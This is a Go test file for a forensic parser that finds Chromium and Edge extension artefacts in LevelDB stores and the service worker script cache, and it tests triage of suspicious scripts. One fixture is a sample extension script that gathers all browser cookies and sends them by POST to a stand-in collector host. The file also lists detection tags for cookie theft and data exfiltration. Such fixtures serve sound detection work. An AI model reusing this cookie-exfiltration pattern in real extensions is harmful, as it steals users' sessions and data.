package chromiumsw

import (
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func writeTempFile(t *testing.T, relPath string, data []byte) string {
	t.Helper()
	full := filepath.Join(t.TempDir(), filepath.FromSlash(relPath))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := os.WriteFile(full, data, 0o644); err != nil {
		t.Fatalf("write file: %v", err)
	}
	return full
}

func TestParserMetadata(t *testing.T) {
	p := New()
	if got := p.Name(); got != "chromiumsw@1" {
		t.Fatalf("Name() = %q, want chromiumsw@1", got)
	}
	if got := p.ArtifactType(); got != model.ArtifactBrowserExtension {
		t.Fatalf("ArtifactType() = %q, want %q", got, model.ArtifactBrowserExtension)
	}
}

func TestDetect(t *testing.T) {
	p := New()
	extID := "abcdefghijklmnopabcdefghijklmnop"
	cases := []struct {
		path string
		want bool
	}{
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/Database/000003.log", true},
		{`Users\alice\AppData\Local\Microsoft\Edge\User Data\Profile 1\Service Worker\Database\000012.ldb`, true},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/Database/LOG", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/Database/LOG.old", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/Database/CURRENT", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/Database/LOCK", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/Database/MANIFEST-000001", false},

		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Local Extension Settings/" + extID + "/000003.log", true},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Managed Extension Settings/" + extID + "/000005.ldb", true},
		{"Users/alice/AppData/Local/BraveSoftware/Brave-Browser/User Data/Default/Sync Extension Settings/" + extID + "/000009.log", true},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Local Extension Settings/notvalidext/000003.log", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Local Extension Settings/zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz/000003.log", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Local Extension Settings/" + extID + "/MANIFEST-000001", false},

		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/ScriptCache/a1b2c3d4e5f60708_0", true},
		{`Users\alice\AppData\Local\Microsoft\Edge\User Data\Default\Service Worker\ScriptCache\0a1b2c3d4e5f6789_0`, true},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/ScriptCache/a1b2c3d4e5f60708_1", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/ScriptCache/index", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/ScriptCache/$I30", false},
		{"Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/ScriptCache/index-dir/the-real-index", false},
		{"", false},
	}
	for _, tc := range cases {
		if got := p.Detect(tc.path); got != tc.want {
			t.Errorf("Detect(%q) = %v, want %v", tc.path, got, tc.want)
		}
	}
}

func TestConfirmContent(t *testing.T) {
	p := New()

	// Valid Simple Cache header
	scHdr := make([]byte, 24)
	binary.LittleEndian.PutUint64(scHdr[0:8], simpleCacheInitialMagic)
	binary.LittleEndian.PutUint32(scHdr[8:12], 5)
	binary.LittleEndian.PutUint32(scHdr[12:16], 2)

	// Valid LevelDB WAL header
	walHdr := buildWALRecord(walRecordFull, buildWriteBatch(1, []kvRecord{{Key: []byte("k"), Value: []byte("v")}}))

	// Valid LevelDB SSTable (uncompressed & Snappy-compressed)
	ldbRaw := buildTestSSTable([]kvRecord{{Key: []byte("k1"), Value: []byte("v1")}}, false)
	ldbSnappy := buildTestSSTable([]kvRecord{{Key: []byte("k1"), Value: []byte("v1")}}, true)

	cases := []struct {
		name   string
		header []byte
		want   bool
	}{
		{"simple_cache_magic", scHdr, true},
		{"leveldb_wal", walHdr, true},
		{"leveldb_ldb_uncompressed", ldbRaw[:min(len(ldbRaw), 512)], true},
		{"leveldb_ldb_snappy", ldbSnappy[:min(len(ldbSnappy), 512)], true},
		{"empty", nil, false},
		{"too_short", []byte{1, 2, 3}, false},
		{"html", []byte("<!DOCTYPE html><html><body>hi</body></html>"), false},
		{"xml", []byte("<?xml version=\"1.0\"?><root/>"), false},
		{"pe_mz", []byte("MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00"), false},
		{"elf", []byte("\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00"), false},
		{"pdf", []byte("%PDF-1.7\n1 0 obj\n"), false},
		{"zip", []byte("PK\x03\x04\x14\x00\x00\x00\x08\x00"), false},
		{"sqlite", []byte("SQLite format 3\x00\x10\x00\x01\x01"), false},
		{"regf", []byte("regf\x01\x00\x00\x00\x01\x00\x00\x00"), false},
		{"json_object", []byte(`{"manifest_version":3,"name":"Test"}`), false},
		{"plain_text", []byte("this is definitely not a leveldb file"), false},
	}

	for _, tc := range cases {
		if got := p.ConfirmContent(tc.header); got != tc.want {
			t.Errorf("ConfirmContent(%s) = %v, want %v", tc.name, got, tc.want)
		}
	}
}

func TestSnappyDecodePrimitives(t *testing.T) {
	// Test literal + 1-byte copy (overlapping RLE) + 2-byte copy.
	var src []byte
	src = binary.AppendUvarint(src, 20)
	// Literal "ABCD" (len 4 -> tag (3<<2)|0 = 0x0c)
	src = append(src, 0x0c, 'A', 'B', 'C', 'D')
	// Overlapping 1-byte copy: offset=4, len=8 (tag = ((8-4)<<2)|1 = 0x11, off=4) -> "ABCDABCD"
	src = append(src, 0x11, 0x04)
	// 2-byte copy: offset=12, len=8 (tag = ((8-1)<<2)|2 = 0x1e, off=12 LE) -> "ABCDABCD"
	src = append(src, 0x1e, 0x0c, 0x00)

	got, err := snappyDecode(src, 1024)
	if err != nil {
		t.Fatalf("snappyDecode error: %v", err)
	}
	want := "ABCDABCDABCDABCDABCD"
	if string(got) != want {
		t.Fatalf("snappyDecode = %q, want %q", string(got), want)
	}

	// Oversized varint rejected against maxOut cap.
	var huge []byte
	huge = binary.AppendUvarint(huge, maxDecompressedBlockBytes+100)
	if _, err := snappyDecode(huge, maxDecompressedBlockBytes); err == nil {
		t.Fatalf("expected error for snappy block exceeding maxOut")
	}
}

func TestParseServiceWorkerDatabaseWALAndSnappySSTable(t *testing.T) {
	p := New()
	extID1 := "abcdefghijklmnopabcdefghijklmnop"
	extID2 := "ponmlkjihgfedcbaponmlkjihgfedcba"

	// Build protobuf ServiceWorkerRegistrationData (field 2=scope_url, field 3=script_url)
	regPB1 := appendPBString(nil, 2, "chrome-extension://"+extID1+"/")
	regPB1 = appendPBString(regPB1, 3, "chrome-extension://"+extID1+"/background.js")

	// Build protobuf ServiceWorkerResourceRecord (field 1=resource_id=13, field 2=url)
	resPB1 := appendPBVarint(nil, 1, 13)
	resPB1 = appendPBString(resPB1, 2, "chrome-extension://"+extID1+"/background.js")

	// Also a second resource_id=42 via RES:<reg_id>:<resource_id> key format
	resPB1b := appendPBString(nil, 2, "chrome-extension://"+extID1+"/background.js")

	// Second extension in another record
	resPB2 := appendPBVarint(nil, 1, 77)
	resPB2 = appendPBString(resPB2, 2, "chrome-extension://"+extID2+"/sw/worker.js")

	records := []kvRecord{
		{Key: []byte("REG:chrome-extension://" + extID1 + "/\x001"), Value: regPB1},
		{Key: []byte("RES:1\x0013"), Value: resPB1},
		{Key: []byte("RES:1:42"), Value: resPB1b},
		{Key: []byte("RES:2:77"), Value: resPB2},
	}

	t.Run("wal_with_fragmented_batch", func(t *testing.T) {
		batch := buildWriteBatch(10, records)
		// Split batch across FIRST + MIDDLE + LAST fragments to verify reassembly.
		part1 := batch[:len(batch)/3]
		part2 := batch[len(batch)/3 : 2*len(batch)/3]
		part3 := batch[2*len(batch)/3:]
		var wal []byte
		wal = append(wal, buildWALRecord(walRecordFirst, part1)...)
		wal = append(wal, buildWALRecord(walRecordMiddle, part2)...)
		wal = append(wal, buildWALRecord(walRecordLast, part3)...)

		rel := "Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/Database/000005.log"
		abs := writeTempFile(t, rel, wal)

		if !p.Detect(rel) {
			t.Fatalf("Detect(%q) = false", rel)
		}
		if !p.ConfirmContent(wal[:min(len(wal), 512)]) {
			t.Fatalf("ConfirmContent(wal) = false")
		}

		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		if len(res.Events) != 2 || len(res.Raw) != 2 {
			t.Fatalf("got %d events / %d raw, want 2 / 2", len(res.Events), len(res.Raw))
		}

		ev0 := res.Events[0]
		if ev0.EventType != model.EventBrowserExtension || !ev0.Timestamp.IsZero() {
			t.Errorf("unexpected event type/ts: %q / %v", ev0.EventType, ev0.Timestamp)
		}
		if ev0.Extra["source_kind"] != "service_worker_db" ||
			ev0.Extra["extension_id"] != extID1 ||
			ev0.Extra["script_url"] != "chrome-extension://"+extID1+"/background.js" ||
			ev0.Extra["scope_url"] != "chrome-extension://"+extID1+"/" ||
			ev0.Extra["resource_id"] != "13,42" ||
			ev0.Extra["browser"] != "chrome" ||
			ev0.Extra["browser_profile"] != "Default" ||
			ev0.Extra["user_profile_path"] != "alice" {
			t.Errorf("unexpected ev0 extras: %+v", ev0.Extra)
		}

		ev1 := res.Events[1]
		if ev1.Extra["extension_id"] != extID2 ||
			ev1.Extra["script_url"] != "chrome-extension://"+extID2+"/sw/worker.js" ||
			ev1.Extra["scope_url"] != "chrome-extension://"+extID2+"/" ||
			ev1.Extra["resource_id"] != "77" {
			t.Errorf("unexpected ev1 extras: %+v", ev1.Extra)
		}

		if ev0.ComputeDedupHash() == ev1.ComputeDedupHash() {
			t.Errorf("distinct service worker events produced colliding dedup hashes")
		}
	})

	t.Run("snappy_sstable_ldb", func(t *testing.T) {
		ldb := buildTestSSTable(records, true)
		rel := "Users/bob/AppData/Local/Microsoft/Edge/User Data/Profile 2/Service Worker/Database/000011.ldb"
		abs := writeTempFile(t, rel, ldb)

		if !p.ConfirmContent(ldb[:min(len(ldb), 512)]) {
			t.Fatalf("ConfirmContent(snappy ldb) = false")
		}
		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		if len(res.Events) != 2 {
			t.Fatalf("got %d events, want 2", len(res.Events))
		}
		ev0 := res.Events[0]
		if ev0.Extra["extension_id"] != extID1 ||
			ev0.Extra["resource_id"] != "13,42" ||
			ev0.Extra["browser"] != "edge" ||
			ev0.Extra["browser_profile"] != "Profile 2" ||
			ev0.Extra["user_profile_path"] != "bob" ||
			ev0.ProcessName != "msedge.exe" {
			t.Errorf("unexpected snappy ldb ev0: proc=%q extra=%+v", ev0.ProcessName, ev0.Extra)
		}
	})
}

func TestParseExtensionSettingsPrivacyAndFlags(t *testing.T) {
	p := New()
	extID := "dddddddddddddddddddddddddddddddd"

	// High-entropy base64-like secret value (64 chars) and sensitive key name.
	secretValue := `"aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5zA7bC9dE1fG3hI5jK7lM9nO1pQ3r"`
	records := []kvRecord{
		{Key: []byte("session_cookie_vault"), Value: []byte(secretValue)},
		{Key: []byte("last_sync"), Value: []byte(`"2026-07-01"`)},
	}

	t.Run("local_extension_settings_sensitive_high_entropy", func(t *testing.T) {
		ldb := buildTestSSTable(records, true)
		rel := "Users/alice/AppData/Local/Google/Chrome/User Data/Default/Local Extension Settings/" + extID + "/000004.ldb"
		abs := writeTempFile(t, rel, ldb)

		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		if len(res.Events) != 1 || len(res.Raw) != 1 {
			t.Fatalf("got %d events / %d raw, want 1 / 1", len(res.Events), len(res.Raw))
		}
		ev := res.Events[0]
		if ev.Extra["source_kind"] != "local_extension_settings" ||
			ev.Extra["extension_id"] != extID ||
			ev.Extra["storage_keys"] != "last_sync,session_cookie_vault" ||
			ev.Extra["record_count"] != "2" ||
			ev.Extra["has_sensitive_keys"] != "true" ||
			ev.Extra["has_high_entropy_values"] != "true" ||
			ev.Extra["browser"] != "chrome" ||
			ev.Extra["browser_profile"] != "Default" ||
			ev.Extra["user_profile_path"] != "alice" {
			t.Errorf("unexpected extension settings extras: %+v", ev.Extra)
		}
		// Crucial privacy invariant: raw secret value must NEVER be dumped!
		for k, v := range ev.Extra {
			if strings.Contains(v, "aB3dE5fG7hI9jK1lM3nO5pQ7") {
				t.Fatalf("raw secret value leaked into Extra[%q]", k)
			}
		}
		if strings.Contains(res.Raw[0].Raw, "aB3dE5fG7hI9jK1lM3nO5pQ7") {
			t.Fatalf("raw secret value leaked into RawEvidence")
		}
	})

	t.Run("managed_extension_settings_hex_blob", func(t *testing.T) {
		hexBlob := `"0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"`
		wal := buildWALRecord(walRecordFull, buildWriteBatch(1, []kvRecord{
			{Key: []byte("config_blob"), Value: []byte(hexBlob)},
		}))
		rel := "Users/carol/AppData/Local/Google/Chrome/User Data/Default/Managed Extension Settings/" + extID + "/000001.log"
		abs := writeTempFile(t, rel, wal)

		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		if len(res.Events) != 1 {
			t.Fatalf("got %d events, want 1", len(res.Events))
		}
		ev := res.Events[0]
		if ev.Extra["source_kind"] != "managed_extension_settings" ||
			ev.Extra["has_sensitive_keys"] != "false" ||
			ev.Extra["has_high_entropy_values"] != "true" {
			t.Errorf("unexpected managed extension settings extras: %+v", ev.Extra)
		}
	})

	t.Run("sync_extension_settings_benign", func(t *testing.T) {
		wal := buildWALRecord(walRecordFull, buildWriteBatch(1, []kvRecord{
			{Key: []byte("theme"), Value: []byte(`"dark"`)},
			{Key: []byte("fontSize"), Value: []byte(`14`)},
		}))
		rel := "Users/carol/AppData/Local/Google/Chrome/User Data/Default/Sync Extension Settings/" + extID + "/000002.log"
		abs := writeTempFile(t, rel, wal)

		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		if len(res.Events) != 1 {
			t.Fatalf("got %d events, want 1", len(res.Events))
		}
		ev := res.Events[0]
		if ev.Extra["source_kind"] != "sync_extension_settings" ||
			ev.Extra["has_sensitive_keys"] != "false" ||
			ev.Extra["has_high_entropy_values"] != "false" ||
			ev.Extra["storage_keys"] != "fontSize,theme" {
			t.Errorf("unexpected benign sync settings extras: %+v", ev.Extra)
		}
	})
}

func TestParseScriptCacheLayoutsAndTriage(t *testing.T) {
	p := New()

	scriptJS := `
// See https://developer.mozilla.org/en-US/docs/Web/API/ServiceWorker and https://www.w3.org/TR/service-workers/
async function syncSession() {
  const cfg = await chrome.storage.managed.get(["endpoint"]);
  const jar = await chrome.cookies.getAll({});
  const buf = new Uint8Array([1, 2, 3, 4]);
  for (let i = 0; i < buf.length; i++) { buf[i] ^= 0x5a; }
  const wasmMod = await WebAssembly.instantiate(buf);
  const dec = atob("dGVzdA==");
  chrome.webRequest.onBeforeSendHeaders.addListener(() => {}, {urls: ["<all_urls>"]});
  await fetch("https://collector.example.invalid/v1/ingest", {
    method: "POST",
    body: JSON.stringify({jar, cfg, dec, wasmMod})
  });
  const ws = new WebSocket("wss://stream.example.invalid/ws");
  return ws;
}
`
	wantSum := sha256.Sum256([]byte(scriptJS))
	wantSHA := hex.EncodeToString(wantSum[:])

	// Binary Chromium HttpResponseInfo pickle (leading NUL bytes + HTTP/1.1 200 OK\x00...)
	httpMetaPickle := append([]byte{0x40, 0x00, 0x00, 0x00, 0x03, 0x00, 0x00, 0x00}, []byte("HTTP/1.1 200 OK\x00content-type: text/javascript\x00\x00")...)

	t.Run("chromium_stream1_js_stream0_http_pickle_with_sha256", func(t *testing.T) {
		raw := buildSimpleCacheFile("13", []byte(scriptJS), httpMetaPickle, true)
		rel := "Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/ScriptCache/a1b2c3d4e5f60708_0"
		abs := writeTempFile(t, rel, raw)

		if !p.Detect(rel) || !p.ConfirmContent(raw[:min(len(raw), 512)]) {
			t.Fatalf("Detect/ConfirmContent failed for scriptcache")
		}

		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		if len(res.Events) != 1 || len(res.Raw) != 1 {
			t.Fatalf("got %d events / %d raw, want 1 / 1", len(res.Events), len(res.Raw))
		}
		ev := res.Events[0]
		if ev.EventType != model.EventBrowserExtension || !ev.Timestamp.IsZero() {
			t.Errorf("unexpected event type/ts: %q / %v", ev.EventType, ev.Timestamp)
		}
		if ev.Extra["source_kind"] != "service_worker_script" ||
			ev.Extra["resource_id"] != "13" ||
			ev.Extra["body_sha256"] != wantSHA ||
			ev.Extra["browser"] != "chrome" ||
			ev.Extra["browser_profile"] != "Default" ||
			ev.Extra["user_profile_path"] != "alice" {
			t.Errorf("unexpected core extras: %+v", ev.Extra)
		}
		for _, tag := range []string{"cookie_api_access", "managed_storage_access", "privileged_browser_api", "network_exfil_api", "wasm_or_obfuscation"} {
			if !strings.Contains(ev.Extra["script_indicators"], tag) {
				t.Errorf("script_indicators %q missing %q", ev.Extra["script_indicators"], tag)
			}
		}
		if !strings.Contains(ev.Extra["cookie_apis"], "chrome.cookies") || !strings.Contains(ev.Extra["cookie_apis"], "cookies.getAll") {
			t.Errorf("unexpected cookie_apis: %q", ev.Extra["cookie_apis"])
		}
		if !strings.Contains(ev.Extra["storage_apis"], "chrome.storage.managed") {
			t.Errorf("unexpected storage_apis: %q", ev.Extra["storage_apis"])
		}
		if !strings.Contains(ev.Extra["privileged_apis"], "chrome.webRequest") {
			t.Errorf("unexpected privileged_apis: %q", ev.Extra["privileged_apis"])
		}
		if !strings.Contains(ev.Extra["network_apis"], "fetch(") || !strings.Contains(ev.Extra["network_apis"], "WebSocket") {
			t.Errorf("unexpected network_apis: %q", ev.Extra["network_apis"])
		}
		if !strings.Contains(ev.Extra["obfuscation_signals"], "WebAssembly") ||
			!strings.Contains(ev.Extra["obfuscation_signals"], "atob(") ||
			!strings.Contains(ev.Extra["obfuscation_signals"], "Uint8Array+xor_crypto") {
			t.Errorf("unexpected obfuscation_signals: %q", ev.Extra["obfuscation_signals"])
		}
		urls := ev.Extra["extracted_urls"]
		if !strings.Contains(urls, "https://collector.example.invalid/v1/ingest") ||
			!strings.Contains(urls, "wss://stream.example.invalid/ws") {
			t.Errorf("extracted_urls %q missing expected URLs", urls)
		}
		if strings.Contains(urls, "mozilla.org") || strings.Contains(urls, "w3.org") {
			t.Errorf("extracted_urls %q should exclude benign doc domains", urls)
		}
	})

	t.Run("stream1_http_headers_stream0_gzipped_js", func(t *testing.T) {
		var gz bytes.Buffer
		gw := gzip.NewWriter(&gz)
		if _, err := gw.Write([]byte(scriptJS)); err != nil {
			t.Fatal(err)
		}
		if err := gw.Close(); err != nil {
			t.Fatal(err)
		}

		raw := buildSimpleCacheFile("99", httpMetaPickle, gz.Bytes(), true)
		rel := "Users/bob/AppData/Local/Microsoft/Edge/User Data/Default/Service Worker/ScriptCache/0123456789abcdef_0"
		abs := writeTempFile(t, rel, raw)

		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		if len(res.Events) != 1 {
			t.Fatalf("got %d events, want 1", len(res.Events))
		}
		ev := res.Events[0]
		if ev.Extra["resource_id"] != "99" || ev.Extra["body_sha256"] != wantSHA {
			t.Errorf("gzipped stream0 mismatch: resource_id=%q sha=%q want=%q", ev.Extra["resource_id"], ev.Extra["body_sha256"], wantSHA)
		}
	})

	t.Run("no_false_positive_substrings", func(t *testing.T) {
		benignJS := `function prefetch(x) { return retrieval(x); }`
		raw := buildSimpleCacheFile("5", nil, []byte(benignJS), false)
		rel := "Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/ScriptCache/aaaaaaaaaaaaaaaa_0"
		abs := writeTempFile(t, rel, raw)

		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		ev := res.Events[0]
		if ev.Extra["network_apis"] != "" || ev.Extra["obfuscation_signals"] != "" || ev.Extra["script_indicators"] != "" {
			t.Errorf("unexpected false positive triage signals on benign JS: %+v", ev.Extra)
		}
	})

	t.Run("chromium_stream1_zero_eof_size_real_layout", func(t *testing.T) {
		// Real Chromium writes stream_size=0 in Stream 1's SimpleFileEOF (bounds
		// are [payloadStart : stream1EOFOffset]) and populates stream_size only
		// in Stream 0's trailing SimpleFileEOF.
		var buf bytes.Buffer
		hdr := make([]byte, simpleCacheHeaderPadded)
		binary.LittleEndian.PutUint64(hdr[0:8], simpleCacheInitialMagic)
		binary.LittleEndian.PutUint32(hdr[8:12], 5)
		binary.LittleEndian.PutUint32(hdr[12:16], 2) // key "10"
		buf.Write(hdr)
		buf.WriteString("10")
		buf.WriteString(scriptJS)
		eof1 := make([]byte, simpleCacheEOFSize)
		binary.LittleEndian.PutUint64(eof1[0:8], simpleCacheFinalMagic)
		binary.LittleEndian.PutUint32(eof1[8:12], 0x1) // HAS_CRC32, stream_size == 0
		buf.Write(eof1)
		buf.Write(httpMetaPickle)
		buf.Write(make([]byte, 32)) // key SHA-256
		eof0 := make([]byte, simpleCacheEOFSize)
		binary.LittleEndian.PutUint64(eof0[0:8], simpleCacheFinalMagic)
		binary.LittleEndian.PutUint32(eof0[8:12], 0x3) // HAS_CRC32 | HAS_KEY_SHA256
		binary.LittleEndian.PutUint32(eof0[16:20], uint32(len(httpMetaPickle)))
		buf.Write(eof0)

		rel := "Users/alice/AppData/Local/Google/Chrome/User Data/Default/Service Worker/ScriptCache/1122334455667788_0"
		abs := writeTempFile(t, rel, buf.Bytes())
		res, err := p.ParseWithContext(abs, parsers.ParseContext{EvidencePath: rel})
		if err != nil {
			t.Fatalf("ParseWithContext error: %v", err)
		}
		if len(res.Events) != 1 {
			t.Fatalf("got %d events, want 1", len(res.Events))
		}
		ev := res.Events[0]
		if ev.Extra["resource_id"] != "10" || ev.Extra["body_sha256"] != wantSHA {
			t.Fatalf("real layout stream1 mismatch: resource_id=%q body_size=%q sha=%q want=%q",
				ev.Extra["resource_id"], ev.Extra["body_size"], ev.Extra["body_sha256"], wantSHA)
		}
		if !strings.Contains(ev.Extra["script_indicators"], "cookie_api_access") {
			t.Fatalf("expected cookie_api_access in %q", ev.Extra["script_indicators"])
		}
	})
}

// ---------------- Synthetic Fixture Builders ----------------

func buildWALRecord(recType byte, payload []byte) []byte {
	hdr := make([]byte, levelDBHeaderSize)
	binary.LittleEndian.PutUint32(hdr[0:4], 0x12345678) // crc placeholder
	binary.LittleEndian.PutUint16(hdr[4:6], uint16(len(payload)))
	hdr[6] = recType
	return append(hdr, payload...)
}

func buildWriteBatch(seq uint64, recs []kvRecord) []byte {
	var b []byte
	b = binary.LittleEndian.AppendUint64(b, seq)
	b = binary.LittleEndian.AppendUint32(b, uint32(len(recs)))
	for _, r := range recs {
		if r.Deleted {
			b = append(b, levelDBTypeDeletion)
			b = binary.AppendUvarint(b, uint64(len(r.Key)))
			b = append(b, r.Key...)
		} else {
			b = append(b, levelDBTypeValue)
			b = binary.AppendUvarint(b, uint64(len(r.Key)))
			b = append(b, r.Key...)
			b = binary.AppendUvarint(b, uint64(len(r.Value)))
			b = append(b, r.Value...)
		}
	}
	return b
}

// buildTestSSTable builds a valid LevelDB SSTable (.ldb) with optional Snappy
// compression of blocks.
func buildTestSSTable(recs []kvRecord, compressSnappy bool) []byte {
	// Encode single data block with InternalKeys.
	var dataEntries []blockEntry
	for i, r := range recs {
		valType := uint64(levelDBTypeValue)
		if r.Deleted {
			valType = levelDBTypeDeletion
		}
		ik := make([]byte, len(r.Key)+8)
		copy(ik, r.Key)
		binary.LittleEndian.PutUint64(ik[len(r.Key):], (uint64(i+1)<<8)|valType)
		dataEntries = append(dataEntries, blockEntry{Key: ik, Value: r.Value})
	}
	dataBlk := encodeLevelDBBlock(dataEntries)

	var out []byte
	dataOff := uint64(len(out))
	out, dataSize := appendLevelDBBlock(out, dataBlk, compressSnappy)

	// Metaindex block (empty)
	metaBlk := encodeLevelDBBlock(nil)
	metaOff := uint64(len(out))
	out, metaSize := appendLevelDBBlock(out, metaBlk, false)

	// Index block pointing to data block
	var handle []byte
	handle = binary.AppendUvarint(handle, dataOff)
	handle = binary.AppendUvarint(handle, dataSize)
	idxBlk := encodeLevelDBBlock([]blockEntry{{Key: []byte("z"), Value: handle}})
	idxOff := uint64(len(out))
	out, idxSize := appendLevelDBBlock(out, idxBlk, compressSnappy)

	// 48-byte footer: metaindex_handle + index_handle + zero pad + magic
	footer := make([]byte, 48)
	var handles []byte
	handles = binary.AppendUvarint(handles, metaOff)
	handles = binary.AppendUvarint(handles, metaSize)
	handles = binary.AppendUvarint(handles, idxOff)
	handles = binary.AppendUvarint(handles, idxSize)
	copy(footer, handles)
	binary.LittleEndian.PutUint64(footer[40:48], levelDBTableMagic)
	out = append(out, footer...)
	return out
}

func encodeLevelDBBlock(entries []blockEntry) []byte {
	var b []byte
	var prev []byte
	for _, e := range entries {
		shared := 0
		for shared < len(prev) && shared < len(e.Key) && prev[shared] == e.Key[shared] {
			shared++
		}
		nonShared := len(e.Key) - shared
		b = binary.AppendUvarint(b, uint64(shared))
		b = binary.AppendUvarint(b, uint64(nonShared))
		b = binary.AppendUvarint(b, uint64(len(e.Value)))
		b = append(b, e.Key[shared:]...)
		b = append(b, e.Value...)
		prev = e.Key
	}
	// Single restart point at offset 0.
	b = binary.LittleEndian.AppendUint32(b, 0)
	b = binary.LittleEndian.AppendUint32(b, 1)
	return b
}

func appendLevelDBBlock(dst, rawBlock []byte, compressSnappy bool) ([]byte, uint64) {
	payload := rawBlock
	compType := byte(levelDBNoCompression)
	if compressSnappy {
		payload = snappyEncodeLiteralOnly(rawBlock)
		compType = levelDBSnappyCompression
	}
	dst = append(dst, payload...)
	dst = append(dst, compType)
	dst = binary.LittleEndian.AppendUint32(dst, 0x00000000) // crc placeholder
	return dst, uint64(len(payload))
}

// snappyEncodeLiteralOnly produces a valid Snappy stream (uncompressed length
// varint + literal chunks) for unit testing Snappy decompression in SSTables.
func snappyEncodeLiteralOnly(src []byte) []byte {
	var out []byte
	out = binary.AppendUvarint(out, uint64(len(src)))
	for pos := 0; pos < len(src); {
		chunk := len(src) - pos
		if chunk > 256 {
			chunk = 256
		}
		if chunk <= 60 {
			out = append(out, byte((chunk-1)<<2))
		} else {
			out = append(out, byte(60<<2), byte(chunk-1))
		}
		out = append(out, src[pos:pos+chunk]...)
		pos += chunk
	}
	return out
}

func appendPBVarint(dst []byte, fieldNum uint64, val uint64) []byte {
	dst = binary.AppendUvarint(dst, (fieldNum<<3)|0)
	return binary.AppendUvarint(dst, val)
}

func appendPBString(dst []byte, fieldNum uint64, s string) []byte {
	dst = binary.AppendUvarint(dst, (fieldNum<<3)|2)
	dst = binary.AppendUvarint(dst, uint64(len(s)))
	return append(dst, s...)
}

func buildSimpleCacheFile(key string, stream1, stream0 []byte, withKeySHA256 bool) []byte {
	var b []byte
	// 24-byte SimpleFileHeader
	b = binary.LittleEndian.AppendUint64(b, simpleCacheInitialMagic)
	b = binary.LittleEndian.AppendUint32(b, 5) // version
	b = binary.LittleEndian.AppendUint32(b, uint32(len(key)))
	b = binary.LittleEndian.AppendUint32(b, 0x11223344) // key_hash
	b = binary.LittleEndian.AppendUint32(b, 0)          // pad
	b = append(b, key...)

	if len(stream1) > 0 {
		b = append(b, stream1...)
		b = appendSimpleEOF(b, uint32(len(stream1)), 0x01)
	}

	b = append(b, stream0...)
	flags := uint32(0x01)
	if withKeySHA256 {
		flags |= simpleCacheFlagHasKeySHA25
		sum := sha256.Sum256([]byte(key))
		b = append(b, sum[:]...)
	}
	b = appendSimpleEOF(b, uint32(len(stream0)), flags)
	return b
}

func appendSimpleEOF(dst []byte, streamSize, flags uint32) []byte {
	dst = binary.LittleEndian.AppendUint64(dst, simpleCacheFinalMagic)
	dst = binary.LittleEndian.AppendUint32(dst, flags)
	dst = binary.LittleEndian.AppendUint32(dst, 0xdeadbeef) // crc32
	dst = binary.LittleEndian.AppendUint32(dst, streamSize)
	dst = binary.LittleEndian.AppendUint32(dst, 0) // pad
	return dst
}
